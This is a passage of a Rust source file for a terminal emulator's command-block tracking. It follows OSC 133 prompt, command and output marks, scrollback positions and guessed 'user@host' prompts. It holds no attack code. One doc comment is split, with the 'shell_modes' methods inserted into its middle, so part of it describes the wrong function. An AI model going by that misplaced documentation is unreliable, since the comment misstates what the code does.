// SPDX-License-Identifier: GPL-3.0-or-later
//! Command blocks: what the shell-integration marks (OSC 133, see `osc133.rs`)
//! say about the terminal content of a pane.
//!
//! A [`Block`] is one prompt with the command typed after it and its output.
//! Marks only ever record *positions* (and times, and the exit code): they
//! never trigger anything. The command's text is read from the terminal grid
//! (between the end of the prompt and the start of the output), never from the
//! escape sequence.
//!
//! # Positions
//! Positions are absolute line numbers: `abs = scrolled + line`, where `line`
//! is the grid line (negative: history) and `scrolled` counts the lines that
//! have moved away since the tracking began. The terminal core does not say
//! how far the content has scrolled, so a [`Tracker`] works it out from a few
//! history rows (their storage address plus a hash of their content) the way
//! the incremental search does. If it cannot be told for sure (resize with
//! reflow, cleared history, reset) the blocks are dropped rather than shown at
//! a wrong place. While the alternate screen is active (vim, less) nothing is
//! recorded and nothing moves.

use std::collections::VecDeque;
use std::sync::{Arc, Mutex, MutexGuard};
use std::time::{Duration, Instant, SystemTime};

use alacritty_terminal::grid::{Dimensions, Grid};
use alacritty_terminal::index::Side;
use alacritty_terminal::index::{Column, Line, Point};
use alacritty_terminal::selection::{Selection, SelectionType};
use alacritty_terminal::term::cell::{Cell, Flags};
use alacritty_terminal::term::{Term, TermMode};

use crate::clock::ClockZone;
use crate::osc133::Mark;
use crate::search::{find_moved, history_probes, Probe};
use crate::selection_text::range_text_capped;

/// Identifies a block for its lifetime (positions in the list shift).
pub type BlockId = u64;

/// Most blocks kept per pane, a safety limit only: blocks live as long as their lines are in
/// the history (at most one block per line), so they grow and go with the scrollback.
pub const MAX_BLOCKS: usize = crate::config::MAX_SCROLLBACK_LINES as usize + 1000;

/// Commands that ran at least this long show their duration.
pub const MIN_SHOWN_DURATION: Duration = Duration::from_secs(2);

/// Largest text (command output) that is copied; more is cut off.
pub const MAX_TEXT_BYTES: usize = 10 * 1024 * 1024;

/// Longest command text that is read from the grid (for notifications and copying).
const MAX_COMMAND_CHARS: usize = 2000;
/// Most bytes of a prompt's text read for its `user@host` (see [`Blocks::prompt_text`]).
const MAX_PROMPT_BYTES: usize = 4096;

/// Finished blocks that nobody has fetched yet are limited to this many.
const MAX_UNREPORTED: usize = 64;

/// A position in absolute line coordinates.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Pos {
    pub line: i64,
    pub col: usize,
}

/// Where a block is in its life.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum State {
    /// The prompt is shown (and a command may be typed); nothing ran yet.
    Prompt,
    /// The command runs (its output started).
    Running,
    /// The command ended.
    Finished,
}

/// One prompt with its command and output.
#[derive(Clone, Debug, PartialEq)]
pub struct Block {
    pub id: BlockId,
    /// First line of the prompt.
    pub prompt_line: i64,
    /// Column where the prompt starts on its first line (`A`); text left of it is no part of it.
    pub prompt_col: usize,
    /// Where the prompt ends and the typed command begins (`B`).
    pub cmd_start: Option<Pos>,
    /// First line of the output (`C`); the command text is everything between
    /// `cmd_start` and this line.
    pub output_start: Option<i64>,
    /// Line after the last output line (`D`).
    pub output_end: Option<i64>,
    /// Exit code as reported (`None`: not reported or still running).
    pub exit: Option<i32>,
    /// When the command started (`C`).
    pub started_at: Option<Instant>,
    /// The same moment on the wall clock (shown by the extra "Start time at command blocks").
    pub started_wall: Option<SystemTime>,
    /// When the command ended (`D`).
    pub finished_at: Option<Instant>,
    /// Found without the shell integration: guessed from a `user@host` prompt at the
    /// cursor and Enter (see [`Blocks::record_estimated`]). The exit code is never known.
    pub estimated: bool,
    /// The command as typed, read from the grid when it started (`C`; a guessed block: when
    /// it ended), so that it is still known once its lines have scrolled away or the blocks
    /// were dropped (see [`read_command`]).
    pub typed: Option<Typed>,
}

/// The command of a block as read from the grid (see [`read_command`]).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Typed {
    /// Trimmed, possibly cut to a sane length; empty if unknown.
    pub text: String,
    /// The text is known to be the whole command and nothing else: the line the user typed
    /// matched the grid, or nothing had to be cut from the end of its line. `false` when a
    /// right prompt (zsh's `RPROMPT`, fish's right prompt) was guessed and cut off, or part of
    /// the command had left the grid: "Run again" refuses such a command.
    pub certain: bool,
}

impl Block {
    fn new(id: BlockId, prompt_line: i64, prompt_col: usize, estimated: bool) -> Self {
        Self {
            id,
            prompt_line,
            prompt_col,
            cmd_start: None,
            output_start: None,
            output_end: None,
            exit: None,
            started_at: None,
            started_wall: None,
            finished_at: None,
            estimated,
            typed: None,
        }
    }

    /// Its command starts now (`at`, the wall clock too); the output begins at absolute line
    /// `output_start`.
    fn start_command(&mut self, output_start: i64, at: Instant) {
        self.output_start = Some(output_start);
        self.started_at = Some(at);
        self.started_wall = SystemTime::now().checked_sub(at.elapsed());
    }

    pub fn state(&self) -> State {
        if self.finished_at.is_some() {
            State::Finished
        } else if self.output_start.is_some() {
            State::Running
        } else {
            State::Prompt
        }
    }

    /// The lines of the typed command (from the end of the prompt up to the line before the output).
    #[cfg(test)]
    pub fn cmd_lines(&self) -> Option<std::ops::Range<i64>> {
        Some(self.cmd_start?.line..self.output_start?)
    }

    /// How long the command ran (`None` while it runs or when it never started).
    pub fn duration(&self) -> Option<Duration> {
        Some(
            self.finished_at?
                .saturating_duration_since(self.started_at?),
        )
    }

    /// Whether the command failed (reported a non-zero exit code).
    pub fn failed(&self) -> bool {
        self.exit.is_some_and(|code| code != 0)
    }

    /// The line after the last line of the block's own content (prompt, command, output).
    /// `None` while the command runs: it reaches to the end.
    fn end_line(&self) -> Option<i64> {
        match self.state() {
            State::Running => None,
            State::Finished => Some(
                self.output_end
                    .unwrap_or(0)
                    .max(self.output_start.unwrap_or(0))
                    .max(self.prompt_line + 1),
            ),
            State::Prompt => Some(
                self.cmd_start
                    .map_or(self.prompt_line, |pos| pos.line)
                    .max(self.prompt_line)
                    + 1,
            ),
        }
    }

    /// The last line of the block's content that is still known (for dropping evicted blocks).
    fn last_line(&self) -> i64 {
        self.end_line().map_or_else(
            || self.output_start.unwrap_or(self.prompt_line),
            |end| end - 1,
        )
    }
}

/// A program in the main screen asked for the mouse (fzf, a pager) and the view shows its
/// screen: the pointer is the program's, so no block header shows over what it drew (see
/// `mouse_report::program_owns_mouse`, which the pane's view applies with Shift and the
/// pane's state too).
pub fn program_has_mouse<T>(term: &Term<T>) -> bool {
    term.mode().intersects(TermMode::MOUSE_MODE) && term.grid().display_offset() == 0
}

/// What the prompt detection without the shell integration saw (see [`Blocks::record_estimated`]).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Estimate {
    /// A new prompt waits at the cursor.
    Prompt,
    /// Enter at that prompt: the typed command starts.
    Command,
}

/// The newest prompt while it waits for a command (see [`Blocks::open_prompt`]), in grid lines.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct OpenPrompt {
    pub id: BlockId,
    /// First line of the prompt and the column it starts at there.
    pub first: i32,
    pub first_col: usize,
    /// Last line of the prompt and the column where the command is typed.
    pub last: i32,
    pub col: usize,
}

/// What the app gets to know when a command has finished (`D`).
#[derive(Clone, Debug, PartialEq)]
pub struct FinishedBlock {
    pub block: Block,
    /// The command as typed (read from the grid, trimmed, possibly cut).
    pub command: String,
    pub exit: Option<i32>,
    pub duration: Option<Duration>,
}

/// What the header of a block shows (see [`Blocks::header_info`]).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct HeaderInfo {
    pub id: BlockId,
    /// Viewport row of the prompt (0 while the prompt is scrolled above the viewport).
    pub row: usize,
    pub state: State,
    pub started_wall: Option<SystemTime>,
    pub duration: Option<Duration>,
    pub exit: Option<i32>,
    pub estimated: bool,
    /// The block has at least one line of output.
    pub has_output: bool,
}

impl HeaderInfo {
    pub fn failed(&self) -> bool {
        self.exit.is_some_and(|code| code != 0)
    }
}

/// The blocks of one pane, shared between the PTY thread (which records marks)
/// and the GUI (which draws and queries them). Lock order: the terminal first,
/// then this.
pub type Shared = Arc<Mutex<Blocks>>;

pub fn shared() -> Shared {
    Arc::new(Mutex::new(Blocks::default()))
}

/// Locks the blocks; a poisoned lock (a panic elsewhere) still gives the data.
pub fn lock(blocks: &Shared) -> MutexGuard<'_, Blocks> {
    blocks
        .lock()
        .unwrap_or_else(std::sync::PoisonError::into_inner)
}

#[cfg(test)]
thread_local! {
    /// Test hook: the next `record` on this thread panics.
    static INJECT_PANIC: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

/// Records a mark like [`Blocks::record`] for the PTY thread, which must never die from it: a
/// panic (a bug) drops all blocks of the pane, switches them off for good and is logged once
/// (without any content). Returns whether the mark was recorded without a panic.
pub fn record_guarded<T>(shared: &Shared, term: &Term<T>, mark: Mark, at: Instant) -> bool {
    let mut blocks = lock(shared);
    if blocks.failed {
        return false;
    }
    let result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        blocks.record(term, mark, at)
    }));
    if result.is_err() {
        blocks.fail();
        log::error!(target: "patina::blocks", "recording a command mark failed; command blocks are off for this pane");
    }
    result.is_ok()
}

/// The blocks of a pane and what is needed to keep them in the right place.
#[derive(Debug)]
pub struct Blocks {
    list: VecDeque<Block>,
    tracker: Tracker,
    next_id: BlockId,
    /// Off when the pane has no scrollback (nothing could be followed then).
    enabled: bool,
    /// Lines of history the terminal keeps at most.
    history_cap: usize,
    unreported: VecDeque<FinishedBlock>,
    /// Recording a mark failed (a panic): the blocks of this pane stay off for good.
    failed: bool,
    /// Most blocks kept (`MAX_BLOCKS`; smaller in tests).
    max_blocks: usize,
    /// The line the user submitted at the newest prompt, as the app's line buffer knows it
    /// for sure (see [`Blocks::note_submitted`]): it tells where the command ends in the grid.
    submitted: Option<String>,
    /// The running command's block after the blocks were dropped (a resize that reflowed,
    /// cleared history, more output than the history keeps between two looks): its end still
    /// comes (`D`, or the next prompt) and is reported with its exit code and duration, so the
    /// done notice does not get lost. Its positions mean nothing any more.
    detached: Option<Block>,
    /// The modes the shell had at its last prompt end, while it was in the foreground (see
    /// `shell_modes.rs`): what a reset brings back.
    shell_modes: Option<TermMode>,
}

impl Default for Blocks {
    fn default() -> Self {
        Self {
            list: VecDeque::new(),
            tracker: Tracker::default(),
            next_id: 1,
            enabled: true,
            history_cap: crate::session::DEFAULT_SCROLLBACK_LINES,
            unreported: VecDeque::new(),
            failed: false,
            max_blocks: MAX_BLOCKS,
            submitted: None,
            detached: None,
            shell_modes: None,
        }
    }
}

impl Blocks {
    /// Tells how many lines of history the terminal keeps. Marks are only kept for
    /// panes with scrollback (without it nothing could be followed); the blocks are
    /// dropped when it is switched off or made smaller.
    pub fn set_scrollback(&mut self, lines: usize) {
        let shrunk = lines < self.history_cap;
        self.history_cap = lines;
        self.enabled = lines > 0;
        if !self.enabled || shrunk {
            self.drop_all();
        }
        if !self.enabled {
            // Nothing is recorded any more: no end would ever come.
            self.detached = None;
            self.submitted = None;
        }
    }

    /// Drops all blocks (their positions cannot be trusted any more); the running command's
    /// block is kept apart so that its end is still reported (see `detached`).
    fn drop_all(&mut self) {
        if let Some(block) = self.list.pop_back() {
            self.detach(block);
        }
        self.list.clear();
        self.tracker.reset();
    }

    /// Keeps `block` apart if its command runs (see `detached`); others just go.
    fn detach(&mut self, mut block: Block) {
        if block.state() != State::Running {
            return;
        }
        if block.typed.is_none() {
            // A guessed block reads its command when it ends; its lines are gone now. What the
            // line buffer saw submitted is the best there is (for the notice only).
            block.typed = self.submitted.take().map(|line| Typed {
                text: shorten(&line.replace(|c: char| c.is_control(), " ")),
                certain: false,
            });
        }
        self.detached = Some(block);
    }

    /// Gives up on the pane's blocks after a failure: nothing is kept or recorded any more.
    fn fail(&mut self) {
        self.failed = true;
        self.list.clear();
        self.unreported.clear();
        self.tracker.reset();
        self.detached = None;
        self.submitted = None;
    }

    pub fn is_empty(&self) -> bool {
        self.list.is_empty()
    }

    #[cfg(any(test, fuzzing))]
    pub fn len(&self) -> usize {
        self.list.len()
    }

    /// A smaller limit than `MAX_BLOCKS`, for tests.
    #[cfg(any(test, fuzzing))]
    pub fn set_max_blocks(&mut self, max: usize) {
        self.max_blocks = max.max(1);
    }

    /// The blocks, oldest first.
    pub fn iter(&self) -> impl DoubleEndedIterator<Item = &Block> {
        self.list.iter()
    }

    /// The block with this id (the list is sorted by id).
    pub fn get(&self, id: BlockId) -> Option<&Block> {
        self.list
            .binary_search_by_key(&id, |block| block.id)
            .ok()
            .map(|index| &self.list[index])
    }

    /// Whether any block failed (a non-zero exit code).
    pub fn has_failed(&self) -> bool {
        self.list.iter().any(Block::failed)
    }

    /// The newest block whose command finished.
    pub fn newest_finished(&self) -> Option<BlockId> {
        self.list
            .iter()
            .rev()
            .find(|block| block.state() == State::Finished)
            .map(|block| block.id)
    }

    /// Index of the first block that may reach down to absolute line `line`: the newest that
    /// starts at or above it, and the one before (its end may share a row with the next prompt).
    fn first_reaching(&self, line: i64) -> usize {
        self.list
            .partition_point(|block| block.prompt_line <= line)
            .saturating_sub(2)
    }

    /// The command of the newest block while it runs (a marked one: read from the grid at
    /// The modes the shell had at its last prompt end (see `shell_modes.rs`), if one was seen
    /// while the shell was in the foreground.
    pub fn shell_modes(&self) -> Option<TermMode> {
        self.shell_modes
    }

    /// Notes the modes the shell has at its prompt's end.
    pub fn set_shell_modes(&mut self, modes: TermMode) {
        self.shell_modes = Some(modes);
    }

    /// `C`), for the evidence log.
    pub fn running_typed(&self) -> Option<Typed> {
        self.list
            .back()
            .filter(|block| !block.estimated && block.state() == State::Running)
            .and_then(|block| block.typed.clone())
    }

    /// The newest block while the shell integration marked it and its command has not ended
    /// (it waits at its prompt or runs). `None` for a guessed block.
    pub fn open_marked(&self) -> Option<BlockId> {
        self.list
            .back()
            .filter(|block| !block.estimated && block.state() != State::Finished)
            .map(|block| block.id)
    }

    /// The command that runs now, if one does (marked or guessed, also one kept apart after
    /// the blocks were dropped): when it started and its text as far as known (read at `C`,
    /// or the line submitted for a guessed one; empty when unknown), for the job overview.
    pub fn running(&self) -> Option<(Instant, String)> {
        let (block, submitted) = match self.list.back() {
            Some(block) if block.state() == State::Running => (block, self.submitted.as_deref()),
            _ => (self.detached.as_ref()?, None),
        };
        let text = match &block.typed {
            Some(typed) => typed.text.clone(),
            None => submitted.map(shorten).unwrap_or_default(),
        };
        Some((block.started_at?, text))
    }

    /// Moves the start of the running command `by` into the past (tests of the job overview).
    #[cfg(test)]
    pub fn backdate_running(&mut self, by: Duration) {
        if let Some(block) = self
            .list
            .back_mut()
            .filter(|block| block.state() == State::Running)
        {
            block.started_at = block.started_at.and_then(|at| at.checked_sub(by));
        }
    }

    /// Takes the finished blocks nobody has looked at yet.
    pub fn take_finished(&mut self) -> Vec<FinishedBlock> {
        self.unreported.drain(..).collect()
    }

    /// Records a mark seen in the stream, with the terminal in the state right after
    /// the mark's sequence. `at` is when it arrived.
    pub fn record<T>(&mut self, term: &Term<T>, mark: Mark, at: Instant) {
        if !self.enabled || self.failed || term.mode().contains(TermMode::ALT_SCREEN) {
            return;
        }
        #[cfg(test)]
        if INJECT_PANIC.with(|flag| flag.replace(false)) {
            panic!("injected panic while recording a mark");
        }
        self.sync(term);
        let (line, col) = self.cursor(term);
        if mark != Mark::PromptStart && self.contradicts(mark, line) {
            // Any other mark above what the newest block covers cannot be explained:
            // what is known can no longer be trusted (a running command's end still counts).
            self.drop_all();
            return self.record(term, mark, at);
        }
        // Marks after a prompt are for a marked one; a guessed block only ends at a real
        // prompt (`A`), which replaces or closes it.
        let real = |block: &&mut Block| !block.estimated;
        match mark {
            Mark::PromptStart => self.start_prompt(term, line, col, at, false),
            Mark::PromptEnd => {
                if let Some(block) = self
                    .list
                    .back_mut()
                    .filter(real)
                    .filter(|block| block.state() == State::Prompt)
                {
                    block.cmd_start = Some(Pos { line, col });
                }
            }
            Mark::OutputStart => {
                let submitted = self.submitted.take();
                let scrolled = self.tracker.scrolled;
                if let Some(block) = self
                    .list
                    .back_mut()
                    .filter(real)
                    .filter(|block| block.state() == State::Prompt)
                {
                    // The typed line ended with a newline; output begins below it.
                    block.start_command(if col > 0 { line + 1 } else { line }, at);
                    // The command is read now, while its lines are surely in the grid.
                    block.typed = Some(read_command(term, scrolled, block, submitted.as_deref()));
                }
            }
            Mark::Finished(code) => {
                if self
                    .list
                    .back()
                    .is_some_and(|block| !block.estimated && block.state() == State::Running)
                {
                    self.finish_last(line, col, code, at, term);
                } else if self.detached.as_ref().is_some_and(|block| !block.estimated) {
                    self.finish_detached(code, at);
                }
            }
        }
        self.ensure_snapshot(term);
    }

    /// Records what the prompt detection without the shell integration saw (see
    /// `userhost.rs`): a new `user@host` prompt waiting at the cursor, or Enter at it. Such
    /// blocks are marked `estimated`; they are never made while a marked prompt waits or a
    /// marked command runs (an `ssh` typed into an integrated shell stays one block).
    /// Returns whether it was recorded (a guessed block started, or its command did).
    pub fn record_estimated<T>(&mut self, term: &Term<T>, estimate: Estimate, at: Instant) -> bool {
        if !self.enabled || self.failed || term.mode().contains(TermMode::ALT_SCREEN) {
            return false;
        }
        self.sync(term);
        if self
            .list
            .back()
            .is_some_and(|block| !block.estimated && block.state() != State::Finished)
            || self.detached.as_ref().is_some_and(|block| !block.estimated)
        {
            return false;
        }
        let (line, col) = self.cursor(term);
        let recorded = match estimate {
            Estimate::Prompt => {
                // The detection only accepts prompts that start their row, and the cursor
                // waits right after them: the command is typed from there.
                self.start_prompt(term, line, 0, at, true);
                if let Some(block) = self.list.back_mut() {
                    block.cmd_start = Some(Pos {
                        line: block.prompt_line,
                        col,
                    });
                }
                true
            }
            Estimate::Command => {
                match self.list.back_mut().filter(|block| {
                    block.estimated && block.state() == State::Prompt && line >= block.prompt_line
                }) {
                    Some(block) => {
                        // Enter ends the typed line; the output begins below it. The command
                        // is read when it ends (a remote echo may still be on its way), with
                        // the submitted line kept for then.
                        block.start_command(line + 1, at);
                        true
                    }
                    None => false,
                }
            }
        };
        self.ensure_snapshot(term);
        recorded
    }

    /// The text cursor as absolute line and column.
    fn cursor<T>(&self, term: &Term<T>) -> (i64, usize) {
        let cursor = term.grid().cursor.point;
        (
            self.tracker.scrolled + i64::from(cursor.line.0),
            cursor.column.0,
        )
    }

    /// Takes the first snapshot of the grid if there is none (see `Tracker::ensure`).
    fn ensure_snapshot<T>(&mut self, term: &Term<T>) {
        let newest = self.list.back().map(|block| block.prompt_line);
        self.tracker.ensure(term, newest);
    }

    /// Enter at the newest prompt while it waits for a command: `line` is the line the app's
    /// line buffer submitted if it knows it for sure (`None`: it does not). It is only a hint
    /// for where the command ends in the grid (see [`read_command`]); input while a command
    /// runs changes nothing.
    pub fn note_submitted(&mut self, line: Option<&str>) {
        if self
            .list
            .back()
            .is_some_and(|block| block.state() == State::Prompt)
        {
            self.submitted = line.map(str::to_owned);
        }
    }

    /// A new prompt at absolute `line`/`col`. A prompt that is redrawn (resize, a multi-line
    /// prompt repainted, clear-screen) replaces the one still waiting for a command, and only
    /// the blocks it lies above are given up: the screen was cleared or redrawn under them.
    fn start_prompt<T>(
        &mut self,
        term: &Term<T>,
        line: i64,
        col: usize,
        at: Instant,
        estimated: bool,
    ) {
        let before = self.list.len();
        if self
            .list
            .back()
            .is_some_and(|block| block.state() == State::Prompt)
        {
            self.list.pop_back();
        }
        while self
            .list
            .back()
            .is_some_and(|block| block.prompt_line >= line || block.last_line() > line)
        {
            if let Some(block) = self.list.pop_back() {
                // A command still running under it is closed below (`close_open_block`).
                self.detach(block);
            }
        }
        let line = match self.rebase_if_empty(line - self.tracker.scrolled) {
            Some(line) => line,
            None => {
                if self.list.len() != before {
                    // The rows the snapshot remembers may belong to what was dropped.
                    self.tracker.snapshot = None;
                }
                line
            }
        };
        self.close_open_block(line, col, at, term);
        // What was submitted at an earlier prompt says nothing about this one.
        self.submitted = None;
        let id = self.next_id;
        self.next_id += 1;
        self.list.push_back(Block::new(id, line, col, estimated));
        while self.list.len() > self.max_blocks {
            self.list.pop_front();
        }
    }

    /// With nothing left to follow, the tracking starts over: absolute lines are grid lines
    /// again. Returns the absolute line of `grid_line` then (`None`: blocks are left, the
    /// tracking goes on). The one place that decides when the tracker may be reset.
    fn rebase_if_empty(&mut self, grid_line: i64) -> Option<i64> {
        if !self.list.is_empty() {
            return None;
        }
        self.tracker.reset();
        Some(grid_line)
    }

    /// Whether a mark at absolute `line` cannot follow from what the newest block says.
    fn contradicts(&self, mark: Mark, line: i64) -> bool {
        let Some(block) = self.list.back().filter(|block| !block.estimated) else {
            return false;
        };
        match (mark, block.state()) {
            (Mark::PromptEnd | Mark::OutputStart, State::Prompt) => line < block.prompt_line,
            (Mark::Finished(_), State::Running) => line < block.output_start.unwrap_or(0),
            // A new prompt is dealt with in `record`.
            _ => false,
        }
    }

    /// A new prompt: an earlier prompt that never ran anything is dropped (an empty
    /// Enter, Ctrl+C); a command that never reported its end is closed.
    fn close_open_block<T>(&mut self, line: i64, col: usize, at: Instant, term: &Term<T>) {
        // A command whose blocks were dropped while it ran ends here too.
        if self.detached.is_some() {
            self.finish_detached(None, at);
        }
        match self.list.back().map(Block::state) {
            Some(State::Prompt) => {
                self.list.pop_back();
            }
            Some(State::Running) => self.finish_last(line, col, None, at, term),
            _ => {}
        }
    }

    /// Ends the running block at the cursor position `line`/`col`.
    fn finish_last<T>(
        &mut self,
        line: i64,
        col: usize,
        code: Option<i32>,
        at: Instant,
        term: &Term<T>,
    ) {
        let scrolled = self.tracker.scrolled;
        let submitted = self.submitted.take();
        let Some(block) = self.list.back_mut() else {
            return;
        };
        block.output_end = Some(if col > 0 { line + 1 } else { line });
        block.exit = code;
        block.finished_at = Some(at);
        if block.typed.is_none() {
            // A guessed block: its command is read now that its echo surely arrived.
            block.typed = Some(read_command(term, scrolled, block, submitted.as_deref()));
        }
        let block = block.clone();
        self.report(block);
    }

    /// Ends the block kept apart (see `detached`) with exit code `code` (only a marked one has
    /// one) and reports it.
    fn finish_detached(&mut self, code: Option<i32>, at: Instant) {
        let Some(mut block) = self.detached.take() else {
            return;
        };
        block.exit = code.filter(|_| !block.estimated);
        block.finished_at = Some(at);
        self.report(block);
    }

    /// Hands a finished block to the app (`take_finished`).
    fn report(&mut self, block: Block) {
        self.unreported.push_back(FinishedBlock {
            exit: block.exit,
            duration: block.duration(),
            command: block
                .typed
                .as_ref()
                .map(|typed| typed.text.clone())
                .unwrap_or_default(),
            block,
        });
        while self.unreported.len() > MAX_UNREPORTED {
            self.unreported.pop_front();
        }
    }

    /// Brings the positions up to date with what has scrolled since the last look
    /// and drops blocks that have left the history (or cannot be placed any more).
    pub fn sync<T>(&mut self, term: &Term<T>) {
        // The alternate screen has no history of its own; the main screen does not move meanwhile.
        if term.mode().contains(TermMode::ALT_SCREEN) {
            return;
        }
        if self.list.is_empty() {
            self.tracker.reset();
            return;
        }
        let newest = self.list.back().map(|block| block.prompt_line);
        match self.tracker.advance(term, newest, self.history_cap) {
            Advance::Lost => self.drop_all(),
            Advance::Kept => {
                let first_kept = self.tracker.scrolled - term.history_size() as i64;
                // The running command's block stays however much output pushed its start out of
                // the history: its end is still to be reported (only the newest block can run).
                while self.list.front().is_some_and(|block| {
                    block.state() != State::Running && block.last_line() < first_kept
                }) {
                    self.list.pop_front();
                }
                if self.list.is_empty() {
                    self.tracker.reset();
                }
            }
        }
    }

    /// The prompt line before (`forward == false`) or after the viewport's first
    /// line `top` (absolute).
    #[cfg(test)]
    pub fn prompt_target(&self, top: i64, forward: bool) -> Option<i64> {
        self.jump_target(top, forward, false).map(|(line, _)| line)
    }

    /// The prompt line and block of the nearest block before (`forward == false`) or after
    /// absolute line `from`; `only_failed`: only blocks whose command failed.
    pub fn jump_target(
        &self,
        from: i64,
        forward: bool,
        only_failed: bool,
    ) -> Option<(i64, BlockId)> {
        let wanted = |block: &&Block| !only_failed || block.failed();
        let found = if forward {
            let first = self.list.partition_point(|block| block.prompt_line <= from);
            self.list.range(first..).find(wanted)
        } else {
            let end = self.list.partition_point(|block| block.prompt_line < from);
            self.list.range(..end).rev().find(wanted)
        };
        found.map(|block| (block.prompt_line, block.id))
    }

    /// Where keys that jump between blocks start from: the prompt of the `selected` block while
    /// it is in the viewport (from `top`, `rows` rows), else the viewport's first line
    /// (`from_end`: the line after its last, so the newest block in view is found first).
    pub fn jump_origin(
        &self,
        top: i64,
        rows: usize,
        selected: Option<BlockId>,
        from_end: bool,
    ) -> i64 {
        let bottom = top + rows as i64;
        selected
            .and_then(|id| self.get(id))
            .map(|block| block.prompt_line)
            .filter(|line| (top..bottom).contains(line))
            .unwrap_or(if from_end { bottom } else { top })
    }

    /// The block whose lines contain the absolute line, if its command runs or ran.
    pub fn block_at(&self, line: i64) -> Option<&Block> {
        let first = self.first_reaching(line);
        let end = self.list.partition_point(|block| block.prompt_line <= line);
        self.list.range(first..end).rev().find(|block| {
            block.state() != State::Prompt && block.end_line().is_none_or(|end| line < end)
        })
    }

    /// The block whose lines contain the absolute line, if it is a finished one.
    pub fn finished_block_at(&self, line: i64) -> Option<&Block> {
        self.block_at(line)
            .filter(|block| block.state() == State::Finished)
    }

    /// What the header of a block shows, and the viewport row it goes on: the prompt's row,
    /// or the first row while the prompt is scrolled above it. `None` for a block that is gone,
    /// waits for a command, is below or above the viewport, over a full-screen program or while
    /// a program has the mouse (see [`program_has_mouse`]).
    pub fn header_info<T>(&mut self, term: &Term<T>, id: BlockId) -> Option<HeaderInfo> {
        self.sync(term);
        if term.mode().contains(TermMode::ALT_SCREEN) || program_has_mouse(term) {
            return None;
        }
        let top = self.viewport_top(term);
        let bottom = top + term.screen_lines() as i64;
        let block = self
            .get(id)
            .filter(|block| block.state() != State::Prompt)?;
        if block.prompt_line >= bottom || block.end_line().is_some_and(|end| end <= top) {
            return None;
        }
        Some(HeaderInfo {
            id,
            row: (block.prompt_line - top).max(0) as usize,
            state: block.state(),
            started_wall: block.started_wall,
            duration: block.duration(),
            exit: block.exit,
            estimated: block.estimated,
            has_output: block
                .output_start
                .zip(block.output_end)
                .is_some_and(|(start, end)| start < end),
        })
    }

    /// The newest marked prompt while it waits for a command, once its end is known. `None`
    /// without one, over a full-screen program, or when part of it has left the grid.
    pub fn open_prompt<T>(&mut self, term: &Term<T>) -> Option<OpenPrompt> {
        self.sync(term);
        if term.mode().contains(TermMode::ALT_SCREEN) {
            return None;
        }
        // A guessed prompt is not a marked one (the `user@host` detection keeps watching it).
        let block = self
            .list
            .back()
            .filter(|block| !block.estimated && block.state() == State::Prompt)?;
        let end = block.cmd_start?;
        let first = self.grid_line(block.prompt_line);
        let last = self.grid_line(end.line);
        let (top, bottom) = grid_bounds(term);
        (top <= first && first <= last && last <= bottom).then_some(OpenPrompt {
            id: block.id,
            first: first as i32,
            first_col: block.prompt_col,
            last: last as i32,
            col: end.col,
        })
    }

    /// First line of the viewport in absolute coordinates.
    pub fn viewport_top<T>(&self, term: &Term<T>) -> i64 {
        self.tracker.scrolled - term.grid().display_offset() as i64
    }

    /// Grid line of an absolute line.
    pub fn grid_line(&self, abs: i64) -> i64 {
        abs - self.tracker.scrolled
    }

    /// The command as typed (see [`Blocks::typed`]).
    #[cfg(any(test, fuzzing))]
    pub fn command_text<T>(&mut self, term: &Term<T>, id: BlockId) -> Option<String> {
        self.typed(term, id).map(|typed| typed.text)
    }

    /// The command of a block as typed and whether that is known for sure (see [`Typed`]).
    /// `None` for a block that is gone, and over a full-screen program (no block action
    /// applies there).
    pub fn typed<T>(&mut self, term: &Term<T>, id: BlockId) -> Option<Typed> {
        if term.mode().contains(TermMode::ALT_SCREEN) {
            return None;
        }
        self.sync(term);
        let block = self.get(id)?;
        Some(match &block.typed {
            Some(typed) => typed.clone(),
            // A guessed block whose command still runs.
            None => read_command(term, self.tracker.scrolled, block, None),
        })
    }

    /// The text of a block's prompt as the grid shows it: from where it starts (`A`) to where
    /// the command begins (`B`); a guessed block's whole first row. `None` for a block that
    /// is gone, a prompt that left the history, and over a full-screen program.
    pub fn prompt_text<T>(&mut self, term: &Term<T>, id: BlockId) -> Option<String> {
        if term.mode().contains(TermMode::ALT_SCREEN) {
            return None;
        }
        self.sync(term);
        let block = self.get(id)?;
        let scrolled = self.tracker.scrolled;
        let grid = term.grid();
        let (top, bottom) = grid_bounds(grid);
        let first = block.prompt_line - scrolled;
        let (last, last_col) = match block.cmd_start {
            Some(start) if start.col > 0 => (start.line - scrolled, Column(start.col - 1)),
            Some(start) => (start.line - scrolled - 1, term.last_column()),
            None => (first, term.last_column()),
        };
        if first < top || first > bottom || last < first {
            return None;
        }
        let from = Point::new(Line(first as i32), Column(block.prompt_col));
        let to = Point::new(Line(last.min(bottom) as i32), last_col);
        Some(range_text_capped(term, from, to, MAX_PROMPT_BYTES).0)
    }

    /// The plain text of a finished block's output without trailing blanks, and
    /// whether it was cut at `cap` bytes.
    pub fn output_text<T>(
        &mut self,
        term: &Term<T>,
        id: BlockId,
        cap: usize,
    ) -> Option<(String, bool)> {
        self.sync(term);
        let (first, last) = self.output_lines(term, id)?;
        let (text, cut) = range_text_capped(
            term,
            Point::new(Line(first), Column(0)),
            Point::new(Line(last), term.last_column()),
            cap,
        );
        Some((text.trim_end().to_owned(), cut))
    }

    /// Selects a finished block's output in the terminal. Returns whether there was anything to select.
    pub fn select_output<T>(&mut self, term: &mut Term<T>, id: BlockId) -> bool {
        self.sync(term);
        let Some((first, last)) = self.output_lines(term, id) else {
            return false;
        };
        let last_column = term.last_column();
        let mut selection = Selection::new(
            SelectionType::Simple,
            Point::new(Line(first), Column(0)),
            Side::Left,
        );
        selection.update(Point::new(Line(last), last_column), Side::Right);
        term.selection = Some(selection);
        true
    }

    /// First and last grid line of a finished block's output, limited to what is still in the grid.
    /// `None` when it has no output or all of it is gone, and over a full-screen program.
    fn output_lines<T>(&self, term: &Term<T>, id: BlockId) -> Option<(i32, i32)> {
        // The grid is the full-screen program's then, not the one the block is in.
